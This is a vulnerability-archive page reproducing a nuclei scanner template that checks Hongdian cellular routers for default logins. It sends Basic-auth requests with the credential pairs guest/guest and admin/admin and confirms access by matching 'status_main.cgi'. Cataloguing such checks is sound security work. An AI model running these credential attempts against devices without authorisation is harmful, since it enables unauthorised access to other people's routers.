---
title: 'hongdian-default-login: Hongdian Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hongdian Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hongdian/hongdian-default-login.yaml
biupoc_url: https://poc.biu.life/ti/WkSMwycyKx3CozfqRLcFjjCccJNFfMPjZ5tc68UZ8FzfswqE7PZHTV8CYl92kRcE3XjAXwA8O9rYIA
references:
- https://router-network.com/hongdian-router-login
- https://www.hongdian.com/en/cellular-router_3.html
- https://router-network.com/hongdian/h8951-lqa
- https://www.hardreset.info/devices/hongdian/hongdian-z1/faq/default-login/default-login/
- https://www.hardreset.info/devices/hongdian/hongdian-h8922-eu/faq/default-login/default-login/
- https://device.report/manual/16092471
- http://www.totalaircard.com/downloads/manual2014/Hongdian_H8922_UM.pdf
- https://www.router-reset.com/default-password-ip-list/Hongdian
- https://www.hongdian.com/en/static/upload/file/20230512/1683877960576168.pdf
- https://s4e.io/tools/hongdian-default-login-scanner
- https://router-net.com/hongdian
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
---

# hongdian-default-login: Hongdian Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WkSMwycyKx3CozfqRLcFjjCccJNFfMPjZ5tc68UZ8FzfswqE7PZHTV8CYl92kRcE3XjAXwA8O9rYIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hongdian Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hongdian default login information was detected.

## PoC

```yaml
id: hongdian-default-login

info:
  name: Hongdian Default Login
  author: gy741
  severity: high
  description: Hongdian default login information was detected.
  reference:
    - https://ssd-disclosure.com/ssd-advisory-hongdian-h8922-multiple-vulnerabilities/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 4
  tags: hongdian,default-login,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
        Accept-Encoding: gzip, deflate
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
        Accept-Encoding: gzip, deflate

    payloads:
      username:
        - guest
        - admin
      password:
        - guest
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "text/html"
        part: header

      - type: word
        words:
          - "status_main.cgi"
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207b89c3fed4d369a84ccdea16d59c4a01edbd19403e72b391c3d062a4889c4246022100ad3a23231b495ca61e44d8725a6916a180bf730e5304fd6984be37676043d7f5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hongdian-default-login-hongdian-default-login.yaml`](../../pocs/2025/2025_hongdian-default-login-hongdian-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hongdian/hongdian-default-login.yaml
- https://router-network.com/hongdian-router-login
- https://www.hongdian.com/en/cellular-router_3.html
- https://router-network.com/hongdian/h8951-lqa
- https://www.hardreset.info/devices/hongdian/hongdian-z1/faq/default-login/default-login/
- https://www.hardreset.info/devices/hongdian/hongdian-h8922-eu/faq/default-login/default-login/
- https://device.report/manual/16092471
- http://www.totalaircard.com/downloads/manual2014/Hongdian_H8922_UM.pdf
- https://www.router-reset.com/default-password-ip-list/Hongdian
- https://www.hongdian.com/en/static/upload/file/20230512/1683877960576168.pdf
- https://s4e.io/tools/hongdian-default-login-scanner
- https://router-net.com/hongdian
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
